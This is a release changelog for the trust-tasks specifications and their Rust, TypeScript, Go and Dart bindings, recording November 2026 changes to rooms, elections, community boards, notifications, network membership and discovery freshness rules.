  Rust, TypeScript, Go and Dart bindings regenerated; check-bindings agrees.

- **vtc/boards**: Appoint, remove and list a board's facilitators ([#1044](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1044))


## [0.37.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.37.2...trust-tasks-rs-v0.37.3) — 2026-11-05


### Added

- **rooms/keys**: Rooms/keys/watch and rooms/keys/changed — a key holder watches rooms for its member's wallet; act 0.12 lists rooms/watch ([#1040](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1040))

A wallet whose member keys are held by its key holder cannot present as
  the member and has no address a host can reach, so it could not use
  rooms/watch ([#1036](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1036)).

- **did-management/stats/set-resolution**: Choose a slot's statistics resolution ([#1041](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1041))

An owner can keep less statistical detail over time for their own DID (coarse, or totals only), or return it to the service's own choice; an administrator can set any level for any slot, including always keeping the finest series. Bindings regenerated.

- **vtc/elections**: Read a deleted board's election tombstone ([#1037](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1037))

vtc/elections/tombstones/show/0.1 (new): an active member or a holder of vtc.elections.manage reads the tombstone the community keeps of an election on a deleted board (VTI-BRD-009) — identifier, manifest digest, ballot box, and each kept board head with the ballot box's signed voting/board/head document as received — so a voter's agent can still check a receipt against the community's record (VTI-VOT-053). No tombstone and an unreadable one are both electionUnknown. Rust, TypeScript, Go and Dart bindings regenerated.

- **rooms**: Rooms/watch and rooms/changed — a content-free signal that a room has moved ([#1036](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1036))

A member who wants to know a room has new records polls
  rooms/records/list with sinceVersion. rooms/watch/0.1 lets it instead
  name an address DID and the version it has read to; the host sends one
  rooms/changed/0.1 to that address the first time the room moves past
  it, then disarms until the member re-arms after reading.

  The signal carries the room and its latest version only, the same
  whatever changed, and is one-way. It reaches a sleeping device through
  the address's mediator queue and the existing push/wake doorbell, so the
  mediator, push gateway and platform push service learn that something
  arrived and nothing of the room. One signal per arming bounds the queue
  and the wake count however busy the room is.

  On the sealed tiers the host never sees a record's kind, so a reaction
  fires a watch as a message does. rooms/changed states how a reader
  decides unread after listing: new message keys, not its own, current;
  reactions, edits, curations and notes are never unread messages, and an
  alert is raised only on what was found.

  A watch is host state that grants nothing and does not move with the
  room. On a private room the address must be used for nothing else.

- **vtc/networks**: 0.2 on vtn/* tasks, and vtc/networks/deliver/0.1 ([#1033](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1033))

vtc/networks/{join,leave,list,show,repudiate,evidence,groups/register} 0.2 reach the network only through vtn/* Trust Tasks signed as the community; a group's registration is the community's signed vtn/groups/register request (servesRole retired) and its endpoint the community's Trust Task endpoint (vtc/_shared/0.7). New vtc/networks/deliver/0.1: a network delivers a broadcast envelope to the community's registered group. 0.1 remains published.

- **vtc/boards**: Delete a closed board, and end its voting when it closes ([#1032](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1032))

- vtc/boards/delete/0.1 (new): a board manager (vtc.boards.manage
    unqualified, with a bound step-up) deletes a closed or archived board
    whose elections have all closed or been cancelled (`notClosed`,
    `electionsRunning`). Removes the board, ideas, notes and each
    election's content; each election keeps a tombstone — identifier,
    manifest digest, kept board heads — for the community's tombstone
    retention (default twelve months, may be unbounded, zero keeps none).
    Answers counts and when the tombstones go (VTI-BRD-007, VTI-BRD-008).
  - vtc/boards/update/0.1: closing a board ends its voting (VTI-BRD-006):
    elections open for voting are closed early, so the count is final;
    those not yet open are cancelled; those that cannot close early run
    on. The response gains an optional `closing` summary. A template
    that does not allow closing early is `templateInvalid` (VTI-BRD-030).
  - vtc/boards/create/0.1: the same template rule; examples in create,
    show, list and update now allow closing early.
  - Rust, TypeScript, Go and Dart bindings regenerated.



### Specifications

- **vtc/elections**: A deleted group's DID is never a member party (VTI-VOT-029) ([#1039](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1039))

vtc/elections/show/0.6, vtc/elections/list/0.5 and
  vtc/elections/tickets/issue/0.3 defined a member party as a
  `roll.memberOf` that is "neither the community's own DID nor one of its
  groups". Once a group is deleted its DID is no longer one of the
  community's groups, so read literally the definition let the election
  fall onto the member-party presentation path, where a holder of an
  unexpired credential the deleted group issued could read it.
  VTI-VOT-029 forbids exactly that: such an election is shown, and
  confirmed to exist, only to a holder of `vtc.elections.manage`, and
  the deleted group's identifier is never treated as a party outside
  the community.

  The member-party test is now decided by what `roll.memberOf` was when
  the election was created; show item 1 and list item 1 say a deleted
  group's election is seen only by a manager; show item 8.3 says a
  presentation of the group's credential shows it to nobody. The
  payload descriptions of show and list say the same.

  Description and prose only: every schema is otherwise unchanged, as
  CONTRIBUTING-SPECS "Version rules" allows in place for a released
  draft version.

- **rooms**: A record's kind, replies and reactions — notes, messages and reactions on every tier ([#1027](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1027))

* spec(rooms): a record's kind, replies and reactions — notes, messages and reactions on every tier

  A room had one kind of record, so a chat-style client's messages read as
  untitled notes in every other client, and nothing let two clients agree
  on a reply or a reaction (Keyring, berkmancenter/keyring-wallet
  docs/upstream/2026-11-rooms-findings.md, finding 2).

  SealedRecordBody (rooms/_shared 0.1 and 0.2, identically) gains two
  optional members, in place and additively, as provenance did:

  - `kind` (RecordKind): an open, lowerCamelCase set — `note`, `message`,
    `reaction` defined. Absent means note; a reader shows a kind it does
    not know as a note and never refuses a record for its kind.
  - `inReplyTo` (RecordReference): another record of the same room, by
    key and optionally the version answered. A reader resolves it only
    against records it can already read, shows a reply whose target is
    unavailable as such, and fetches nothing because of it.

  Reactions are records of kind `reaction` carrying their target in
  `inReplyTo` and a value of at most 64 characters on one line in `body`;
  one per author, value and target; withdrawn by rewriting the same key
  with an empty body. Edits are what they already were: a new version
  under the same key — nothing is added, and a version by another author
  is never shown as the earlier author's edit. A file record's `body` is
  its caption, which a reader SHOULD show.

  Readers that predate the members refuse them by rule (1), so a writer
  SHOULD NOT write them until its room's readers accept them — and the
  spec says plainly a writer cannot check that: a sealed body carries no
  schema version and members publish no reader capabilities.

  rooms/records/put/0.5 (extends 0.4) adds `kind` and `inReplyTo` to an
  open room's closed `cleartext`; the host stores and serves them and
  never acts on them. rooms/keys/act/0.11 (extends 0.10) adds put/0.5 to
  its table. Libraries regenerated.

- **rooms**: A removed member can rejoin — prior group state is a prior membership, not a join, corrected in place ([#1031](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1031))

* spec(rooms): a removed member can rejoin — prior group state is a prior membership, not a join, corrected in place

  rooms/keys/welcome 0.1 required a recipient holding group state for
  `roomId` for the member to answer `alreadyJoined`, and in the same
  paragraph said rejoining is "a removal followed by a fresh invitation".
  A member removed by a commit keeps its group state — rooms/keys/open 0.2
  and rooms/keys/file-key 0.2 answer `unknownEpoch` with reason `removed`
  from it — so the MUST refused the very Welcome the paragraph said
  rejoining uses, and a removed member could never be admitted again.
  rooms/owner/group/remove 0.4 and rooms/owner/revoke 0.1 both describe
  re-admission as fresh credentials plus a new leaf. Welcome's Retention
  section also said to discard the state on removal, contradicting the
  `removed` reason and file-key's "removal is forward-only".

  - welcome 0.1: state from which a processed commit removed the member is
    a prior membership. A recipient holding only prior memberships MUST
    process a Welcome under a valid, unconsumed invitation and MUST keep
    each prior membership, unmerged, for records sealed under the epochs
    it covers (subject to the epoch floor). `alreadyJoined` is for current
    state only. Prior memberships cover [join epoch, removal epoch) and
    never overlap.
  - open 0.2: the record's epoch chooses the state — current when E is at
    or after its join epoch, else the prior membership covering E; E in a
    gap between a removal and the next join is `unknownEpoch` / `removed`
    with that `removedAtEpoch`. Never a retry under another state.
  - file-key 0.2: the same selection for `open`; a principal holding only
    prior memberships answers `seal` with `noGroup`.
  - group/remove 0.4: re-admission points at welcome's rule.

  No wire change: no member, code or reason added or removed. All four
  specifications are `draft`, so the prose correction is made in place
  (SPEC §5.2). Regenerated bindings change only error-code doc text.



## [0.37.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.37.1...trust-tasks-rs-v0.37.2) — 2026-11-04


### Added

- **trust-task-discovery**: Publish 0.4, a responder advertises the horizon up to which it honours a stated expiresAt ([#1030](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1030))

SPEC §7.2 (Bounding the record) applies a consumer's maximum age only where a
  document states no expiresAt, and since trust-tasks-rs 0.37 ([#1021](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1021))
  validate_freshness does so, honouring a stated expiry up to the policy's
  expiry_horizon. discovery 0.3 cannot describe that: its window "governs
  issuedAt only" and its responder refuses any document past
  issuedAt + maxAgeSeconds + clockSkewSeconds, whatever expiresAt it states. A
  responder that honours an expiry could only advertise a narrower window than
  it applies, and a producer could not learn that stating an expiry keeps a long
  delivery acceptable.

  - specs/trust-task-discovery/0.4: acceptanceWindow gains an optional
    expiryHorizonSeconds (whole seconds, at least 1), and the spec defines a
    document's acceptance end: issuedAt + maxAgeSeconds without an expiresAt;
    the earlier of expiresAt and issuedAt + expiryHorizonSeconds with one; and,
    where the window carries no horizon, the earlier of expiresAt and
    issuedAt + maxAgeSeconds, which is what a 0.3 window says.
    - Responder: MUST NOT advertise a horizon wider than it applies, nor one at
      all if it applies its maximum age whatever expiresAt states.
    - Discoverer: send bounds follow the acceptance end. MAY state an expiresAt
      within the horizon, no later than it will pursue delivery, instead of
      issuing a chain of new attempts; a new attempt carries it unchanged.
      Absent a horizon, it MUST assume the maximum age applies to every
      document.
    - AcceptanceWindow is closed in 0.3, so an added optional member is a MINOR
      increment (§5.2): a new version, not an edit.
    - Response-side invalid examples: a zero horizon, a duration string, and a
      fractional entry-level horizon.
  - trust-tasks-rs: DiscoveryRegistry::respond_to_v0_4 is the current answer.
    acceptance_window_from reads the policy's expiry_horizon, and
    expiry_horizon() sets one by hand. respond_to_v0_3 moves to
    discovery/superseded.rs and states the window without the horizon (narrower
    than applied, which 0.3 permits).
  - trust-tasks-https: enable_discovery answers 0.4, and 0.3 beside 0.2 and 0.1.
  - trust-tasks-dart-https: enableDiscovery answers 0.4. Dart's FreshnessPolicy
    has no horizon, so its window states none, which says the maximum age
    applies to every document. 0.3 moves to the superseded block.
  - Examples and tests that named the 0.3 types use 0.4.
  - Bindings regenerated (Rust, TS, Go, Dart). 0.3 is superseded.

  Follows from #1021 and trustoverip/dtgwg-vti-spec#96 (VTI-OPS-024,
  VTI-OPS-028, VTI-TRN-048), whose implementation in
  OpenVTC/verifiable-trust-infrastructure states delivery deadlines as expiresAt.



### Specifications

- **process-attestation**: Declare outcome evidence, bind receipts by digest, add the CPoE profile ([#994](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/994))

* spec(process-attestation): declare outcome evidence, bind receipts by digest, add the CPoE profile



## [0.37.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.37.0...trust-tasks-rs-v0.37.1) — 2026-11-04


### Added

- **vtc/boards**: Community boards — propose ideas, leave notes, vote on each accepted idea through its own election (vtc/boards/*/0.1) ([#1025](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1025))

Thirteen tasks implementing the VTI Community Boards chapter (VTI-BRD-001 – VTI-BRD-080): create, update, list and show a board; propose, update, withdraw, decide (accept opens an election from the board's template) and select ideas; add, list, withdraw and hide notes. A board never reports tickets or ballots (VTI-BRD-033); the shared ElectionTemplate is a manifest less the members the community fills in per idea, and is never binding.



## [0.37.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.10...trust-tasks-rs-v0.37.0) — 2026-11-04


### Added

- **vta/collection**: Claim, release and list who collects a persona DID's messages at the mediator ([#1023](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1023))

Implements dtgwg-vti-spec's collection for the principal's identifiers
  (VTI-NTF-080 – VTI-NTF-092).

  A VTA collects, at the mediator each DID document advertises, the messages
  for every identifier whose messaging keys it holds in one of the principal's
  trust contexts — its personas — unless a client has claimed it. The mediator
  permits one connection per DID, so at most one party collects at a time.

  New tasks (family vta/collection, category messaging):

  - vta/collection/claim/0.1 — a client becomes an identifier's one collector
    until a stated end (a lease, at most thirty days), or renews its claim. The
    VTA stops collecting and closes its connection before it grants; the client
    connects only after the grant and closes before the end unless renewed.
    notCollectable, claimHeld, claimNotRenewable. Retry class 2.
  - vta/collection/release/0.1 — the claimant ends its claim at once, having
    stopped collecting; any other party with standing makes it unrenewable,
    and it still ends at its end. notCollectable. Retry class 2.
  - vta/collection/list/0.1 — who collects for each identifier of a context:
    the VTA, a claimant (with the end and whether renewable), or nobody, with
    the reason (limit, conflict).

- **rs**: A stated expiresAt replaces the maximum age, up to an expiry horizon ([#1021](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1021))

SPEC §7.2 (Bounding the record) applies the maximum age over issuedAt
  "where expiresAt is absent". validate_freshness applied it whatever the
  document stated, so a document whose producer stated a day-long expiry was
  refused as stale after five minutes, and a store-and-forward delivery could
  outlive only the consumer's maximum age.

  - validate_freshness applies max_age only to a document without an
    expiresAt. One with an expiresAt is bounded by it (validate_basic),
    clamped to issuedAt + expiry_horizon (+ skew): accepted until then,
    refused as expired after, never refused for stating a later instant.
  - FreshnessPolicy gains expiry_horizon and with_expiry_horizon;
    consequential() sets DEFAULT_EXPIRY_HORIZON (30 days). The default
    policy sets none.
  - record_expiry clamps the same way, so the replay record lasts exactly as
    long as the document is acceptable. Without an issuedAt the horizon has
    nothing to run from and the expiry stands: a horizon from first sight
    would drop the record while a copy is still acceptable.
  - FreshnessPolicy is now #[non_exhaustive].

  Breaking, in behaviour as well as API: a consumer that caps its replay
  record at issuedAt + max_age + skew, relying on validate_freshness to
  refuse older documents, must cap at record_expiry instead, or an
  expiresAt-bounded document accepted past its max age would execute twice.



### Specifications

- **vta/collection**: Category notifications, a disabled reason, and the 24-hour lease ([#1024](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1024))

Follows dtgwg-vti-spec#97's VTI-NTF-093 and lease recommendation.

  - Category messaging -> notifications for claim, release and list.
  - NotCollectedReason gains `disabled` (appended): the operator has not
    enabled collection by default (VTI-NTF-093). Claims are still granted,
    renewed, released and listed while it is off; notCollectable and list
    scope now refer to the identifiers VTI-NTF-080 names whether or not it is
    enabled, and a claimant's release resumes collection only where enabled.
  - Claim: a producer SHOULD request 86400 seconds and renew at half the
    period granted; the VTA's stated maximum SHOULD NOT exceed thirty days.

  Rust, TS, Go and Dart bindings regenerated.



## [0.36.10](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.9...trust-tasks-rs-v0.36.10) — 2026-11-03


### Added

- **vtn**: The Verifiable Trust Network's own Trust Tasks (vtn/*/0.1) ([#1020](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1020))

A Verifiable Trust Network curates communities and networks into a
  nestable published set (VTI-VTN-001 - 063). Its API was interim REST;
  these are its Trust Tasks:

  - a listed party toward the network: entries/show, membership/{offer,
    acknowledge,repudiate}, groups/register, relay/deliver, roles/list,
    rooms/{list,pass}
  - reading the published set: directory/{search,federated,summary},
    graph/{show,member}
  - administration: listings/{create,update,suspend,reinstate,remove,list,
    show}, audit/list, groups/list, broadcasts/{send,list,show},
    outbox/{list,retry}
  - the network as a member of a parent: memberships/{list,join,repudiate,
    leave,groups/add}
  - vtn/_shared/0.1: entry, directory, graph, groups, relay, membership and
    rooms shapes

  Trust Tasks are the API; DTG credentials remain the evidence: lists/1,
  the VMC pair, repudiates/1, and a revocable groupRegistered acceptance
  binding the signed vtn/groups/register request by digest. Browser
  sign-in reuses auth/oob/* and auth/signing-key/*. Short lifetimes for
  anything not revocable: room passes at most 24 hours, broadcasts at
  most 7 days.

- **vetting**: Recover or reset a hidden-vetting key (vtc/vetting/vetters/pcs-binding/{show,reset}/0.1, vta/pcs/vetter/recover/0.1) ([#1018](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1018))

* feat(vtc,vta): recover or reset a hidden-vetting key — vtc/vetting/vetters/pcs-binding/{show,reset}/0.1 and vta/pcs/vetter/recover/0.1

  A community binds each vetter to one PCS identifier for good, so a vetter
  whose VTA engine lost track of its key was locked out of hidden vetting
  for as long as they stayed a member; revoking and re-granting the vetter
  role does not touch the binding.

  - vtc/vetting/vetters/pcs-binding/show/0.1: a member reads their own
    binding, and the state of any reset.
  - vta/pcs/vetter/recover/0.1: the VTA searches the keys it can derive for
    the context and restores the bound one, while the engine's current key
    holds nothing a community issued.
  - vtc/vetting/vetters/pcs-binding/reset/0.1: an administrator resets the
    binding when the key is gone. A new identifier is bound only once no
    label the old one enrolled under is live, and a retired label never
    comes back, so the member is never counted twice.

  pcs-root/0.1 and the vta/pcs conventions point at the new tasks.

- **notifications**: Deposit to the VTA, the community's received notifications, and four fixes ([#1017](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1017))

Follow-up to #1012, implementing dtgwg-vti-spec's Notifications follow-up
  (VTI-NTF-006, 025, 034, 047, 054 – 056, 070 – 074).

  New tasks:

  - vta/notifications/deposit/0.1 — a client that receives a notify or relay
    for a DID whose keys its VTA holds (a persona DID whose mediator socket the
    client holds) hands the document to the VTA exactly as received. The VTA
    verifies it exactly as a direct delivery, counts for acceptance the party
    that delivered the document and never the depositing client, keeps one
    record per originator and notificationId, and answers with the same
    receipt whatever it did. Gated by standing in the context; retry class 2;
    notAddressedHere, documentInvalid.
  - vtc/notifications/list/0.1, show/0.1 — a community's administrators read
    the notifications addressed to the community (vtc.notifications.read).
  - vtc/notifications/relay/0.1 — an administrator's decision to relay one to
    all members, one group's or one role's (vtc.notifications.relay, qualified
    by group), refused until the disclosure is acknowledged; never to the
    community itself, the originator or any earlier relayer; later revisions
    follow without a further decision. destructive; retry class 2.

  Fixes to notifications/notify/0.1 and notifications/relay/0.1, prose only
  (no schema, error code or proof requirement changes):

  - relay producer item 2 now agrees with consumer item 2: a relayer may relay
    only where its relay makes at most four relays in all.
  - notification and relay proofs carry proofPurpose authentication with the
    operational key (VTI-KEY-081/082); examples updated from assertionMethod.
    VTI-KEY-107 applies to the relay received, not to forwarded layers.
  - a withdrawal keeps the period of the revision it replaces.
  - the originator re-checks VTI-NTF-005 for every revision it issues, except
    a withdrawal; election withdrawal covers an early close.
  - a relayer never relays to the originator or an earlier relayer.



## [0.36.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.8...trust-tasks-rs-v0.36.9) — 2026-11-03


### Added

- **git-ns**: Bridge event 0.6 and job 0.7 — orphaned namespaces, and binding an owner again ([#1015](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1015))


## [0.36.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.7...trust-tasks-rs-v0.36.8) — 2026-11-03


### Added

- **vtc/networks**: A community's side of Verifiable Trust Network membership ([#1014](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1014))

A Verifiable Trust Network (VTN) curates communities and networks
  (dtgwg-vti-spec 11a-vtn.md, VTI-VTN-001..063). Listing is one-sided;
  membership is the listed party's acknowledgement. These tasks are the
  community's side of that relationship.

  - vtc/networks/list, vtc/networks/show (0.1): the community's network
    memberships, with the credentials that evidence each state.
  - vtc/networks/join (0.1): accept a listing. The community checks the
    network at the URL is the DID the administrator named, verifies the
    listing, registers groups for the network's roles (required ones first),
    signs the acknowledgement as itself and verifies the grant.
  - vtc/networks/repudiate (0.1): reject a listing; the network publishes
    the repudiation beside it (VTI-VTN-012).
  - vtc/networks/leave (0.1): depart by repudiating the grant (VTI-VTN-053).
  - vtc/networks/groups/register (0.1): nominate a community group to serve
    a network role. The community is the registrant; the network learns
    the group's DID, never its members.
  - vtc/networks/notice (0.1): the community passes a network broadcast on
    to members of the registered group, carrying the network's signed
    envelope unchanged. Distinct from notifications/notify, which carries
    a reference and none of the content (VTI-NTF-003).
  - vtc/networks/evidence (0.1): a member gets the registration and
    acceptance linking their group to a network, to present for a network
    room pass.

  The shared NetworkMembership, RegisteredGroup and RoleAssignment records
  are in vtc/_shared/0.6/network-membership.schema.json. Rust, TypeScript,
  Go and Dart bindings are regenerated.

- **notifications**: A generic notification family — notify, relay, and the VTA's list, show and dismiss ([#1012](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1012))

notifications/notify/0.1 tells the party a DID names (an individual,
  group, community or network) that a thing exists it, or those it stands
  for, may take part in: where it is held, its identifier there, the task
  that opens it, and the audience it concerns, with a kind from an
  extensible registry (`election` registered) and nothing of the thing's
  content. Signed by the originator; deduplicated by issuer +
  notificationId, with revision for change and withdrawal; the receipt is
  the same whatever the recipient did.

  notifications/relay/0.1 lets the addressee pass it on, carrying the
  received document whole and opaque so every signed member survives; the
  recipient verifies every layer, to at most four relays.

  vta/notifications/list, show and dismiss (0.1) are the principal's view
  of what its VTA holds, per context; show returns the delivering document
  as received.

  Implements VTI-NTF-001 – VTI-NTF-063 (trustoverip/dtgwg-vti-spec#91).

- **voting**: A member-party election's ticket claim says nothing to an unproven claimant, and a presentation outage is indeterminate whatever the election (vtc/elections/tickets/issue/0.3, vtc/elections/show/0.6, vta/pcs/voter/register/0.5, vta/pcs/voter/read/0.6) ([#1011](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1011))

Follows trustoverip/dtgwg-vti-spec#90 (VTI-VOT-015 - VTI-VOT-018,
  VTI-VOT-025).

- **voting**: An election put to a member party's members is shown only to a reader who proves that membership (vtc/elections/show/0.5, vtc/elections/list/0.5, vta/pcs/voter/read/0.5) ([#1010](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1010))

Follows trustoverip/dtgwg-vti-spec VTI-VOT-015/016. Under show/0.4 and
  list/0.4, an election whose credential roll names a member party was shown
  to any caller, so its title, questions and options were public.

  - vtc/elections/show/0.5 (extends 0.4): optional `presentation` in the form
    tickets/issue/0.2 carries (nonce = document id, domain/aud = community,
    in a document the holder signs). Considered only for a member-party
    election the caller cannot otherwise see, in a signed document within the
    acceptance window and used once; checked as tickets/issue/0.2 item 5.2 to
    5.4. Every failure, indeterminate included, is electionUnknown. Never a
    refusal for carrying one. maxDocumentBytes.request 98304.
  - vtc/elections/list/0.5 (extends 0.4): prose only. A member-party
    election is listed only to administrators and the party itself; to
    everyone else it is omitted, with no stub. A list never carries a
    presentation.
  - vta/pcs/voter/read/0.5: signs list/0.5 and show/0.5; optional
    `membershipCredential` (only with read = show, a dependentSchemas rule),
    which the engine presents from the vault in the show it signs. New code
    membershipCredentialUnusable.
  - CONVENTIONS.md: a Member-party election term, and the §4 row for
    list/show.

- **voting**: A credential roll, proven when the ticket is claimed (voting/_shared/0.4, vtc/elections/tickets/issue/0.2) ([#1008](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1008))

* feat(voting): a credential roll, proven when the ticket is claimed (voting/_shared/0.4, vtc/elections/tickets/issue/0.2)

  Follows trustoverip/dtgwg-vti-spec#88 (VTI-VOT-021, VTI-VOT-022,
  VTI-VOT-025 – VTI-VOT-028, VTI-VOT-090).

  voting/_shared/0.4 appends `credential` to the roll rule, with `roll.memberOf`
  naming exactly one DID: the community, one of its groups, or a community or
  network it recognises. memberOf is required with `credential` and refused with
  every other rule, and `listed` is refused with `credential` (dependentSchemas,
  which the generators read as an optional member). Disclosure gains an optional
  RollCredentialDisclosure saying whose credential counts (VTI-VOT-090).

  Every task carrying the manifest takes a new version re-pinned to 0.4, and the
  signed reads name the newer reads. vtc/elections/tickets/issue/0.2 (extends 0.1)
  carries the membership presentation, bound to the document's id and the
  community, checked at issuance, with five appended error codes.
  vtc/elections/create/0.5 refuses an untrusted memberOf (rollUntrusted,
  rollIndeterminate). vta/pcs/voter/register/0.4 presents a vault credential in
  the ticket document it signs. vtc/elections/list/0.4 (extends 0.3) says who sees
  an election under a credential roll.



## [0.36.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.6...trust-tasks-rs-v0.36.7) — 2026-11-02


### Added

- **vtc/rooms/community**: Archive, unarchive, remove and removal/cancel 0.1; get/list 0.4, members/add+list 0.2, memberships/list 0.2 ([#1006](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1006))

A community could create a room it owns and change its members, but never
  close or end one. This adds an owner's lifecycle for a community-owned room,
  distinct from the host's computed clock (live/lapsed/dormant/reclaimable):

  - active
  - archived, with an access: readOnly (members keep reading; the host refuses
    every write, upload and curation) or noAccess (the community's VTA resets
    the room — one `room` withdrawal — and re-issues the community's own
    credentials; each admitted member becomes `suspended`). Open offers are
    withdrawn either way. Reversible: vtc/rooms/community/unarchive restores
    suspended members in the background by re-issuing their membership and
    authority, collected as an offers/list renewal.
  - removalScheduled: only from archived (removal is the second of two
    deliberate acts). The room is noAccess and its content kept until purgeAt,
    after a grace period (graceDays, or the community's configured default;
    30 days in the reference implementation). vtc/rooms/community/removal/cancel
    returns it to archived/noAccess.
  - purging: graceDays 0, or the grace period ended. Deletes every record,
    epoch link, commit, revocation list, file in every storage config, transfer
    and the host record; drops kept credentials and owed removals; unbinds
    groups; stops serving a serverless DID log; SHOULD have the VTA delete the
    room's DID (a refusal there does not hold the purge). Retried with backoff,
    progress in status.purge, never reversible.
  - removed: a tombstone with the host record as it last stood.

  A change part-way through at the VTA (a reset the host accepted before the
  community's own credentials were re-issued) is reported as
  status.pendingChange and finished by the community.

  New shared definitions in vtc/_shared/0.5 (RoomState, ArchiveAccess,
  RoomStatus, PendingChange, PurgeProgress, CommunityRoomV3, MemberStateV2,
  RoomMemberV2, RoomMembershipV2). get/list 0.4 carry status (list gains a
  `states` filter; removed rooms only when asked for); members/add 0.2 refuses
  a room that is not active (wrongState); members/list 0.2 and
  memberships/list 0.2 add `suspended`, and memberships/list the room's own
  state so member surfaces can say read-only, closed or going away.
  rooms/keys/act 0.10 adds vtc/rooms/memberships/list/0.2 to its table so a
  member's key holder can sign it.

  Rust, TS, Go and Dart bindings regenerated.



## [0.36.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.5...trust-tasks-rs-v0.36.6) — 2026-11-01


### Added

- **voting**: TextReleaseThreshold may be as low as 1, disclosed below 10 (voting/_shared/0.3) ([#1002](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1002))

* spec(voting): textReleaseThreshold may be as low as 1, disclosed below 10 (voting/_shared/0.3)

  VTI-VOT-065 now lets an election release text answers from a threshold of
  1: it MUST be at least 1 and SHOULD be at least 10, and below 10 the
  disclosure a member is shown before requesting a ticket MUST say so and
  that a written answer may identify its author (VTI-VOT-090). Small
  communities and surveys need written answers; the risk is disclosed rather
  than forbidden.

  voting/_shared/0.3 is 0.2 with Manifest.textReleaseThreshold minimum 1.
  Every task whose schema carries the Manifest gets a new version pinned to
  it: voting/election/register/0.3, voting/election/show/0.3,
  vta/pcs/trustee/{deal/0.4, enrol/0.3, justify/0.4, keys/0.4},
  vta/pcs/vote/0.3, vta/pcs/vote-encrypted/0.4, vta/pcs/voter/register/0.3,
  vtc/elections/create/0.4 and vtc/elections/show/0.3. The two signed reads
  that name a show version on the wire move with it: vta/pcs/trustee/read/0.3
  and vta/pcs/voter/read/0.3. Prose references in current specs follow.



## [0.36.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.4...trust-tasks-rs-v0.36.5) — 2026-11-01


### Added

- **vtc/elections/ballot-boxes/list**: 0.1 reads the community's trusted ballot boxes ([#998](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/998))

A manifest must name one of the community's trusted voting services in
  ballotBox (VTI-VOT-082), or vtc/elections/create refuses it with
  ballotBoxNotTrusted, but nothing let an administrator read that list: they
  had to ask whoever operates the community's host. VTI's console manifest
  builder could offer only a free-text DID field.

  vtc/elections/ballot-boxes/list/0.1 answers a holder of
  vtc.elections.manage with every trusted ballot box: its DID exactly as
  ballotBox must name it, and the operator and sameOperator members are shown
  for an election naming it (VTI-VOT-090), so the administrator choosing one
  sees what their members will. Read-only; the list stays host configuration,
  changed by no task.

  Rust, TS, Go and Dart bindings regenerated.



## [0.36.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.36.3...trust-tasks-rs-v0.36.4) — 2026-10-30


### Added

- **vta/webvh/dids/update**: 1.1 lists or removes an existing log's did:scid alias ([#992](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/992))

* feat(vta/webvh/dids/update): 1.1 lists or removes an existing log's did:scid alias

  Every did:webvh log is also a did:scid:vh:1 identity, but the two are distinct
  subjects until the did:webvh document lists the did:scid DID URL in
  alsoKnownAs (VTI-KEY-164). create/1.2 lists it in the first entry by default;
  a log created before it, or without it, had no way to get it but sending a
  whole replacement document with a hand-built DID URL — and the src encoding
  (`%3A` for a port, `/` for each `:`) is exactly what a client gets wrong.

  1.1 adds `scidAlsoKnownAs` (boolean): true lists the DID URL for the log's
  current location (replacing one left from before a move), false removes
  every did:scid entry naming this SCID. The agent derives the DID URL; the
  caller never writes it. The response reports `scidAlsoKnownAs` and
  `scidDidUrl`. New codes: `scidAliasRequired` (removing the alias of an
  identity the agent presents as did:scid, VTI-KEY-166) and `noChange` (an
  entry identical to the latest is not published, so the update key is not
  rotated for nothing).

  This is the pre-key-role path: vta/dids/update refuses every identity created
  before key roles (notKeyRoleIdentity), which is every did:webvh DID that
  exists today. Only adds, so 1.1 extends 1.0. All four bindings regenerated.

- **peer-check**: Peer-check/ask 0.1 — a signed yes or no from a peer's own device ([#973](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/973))

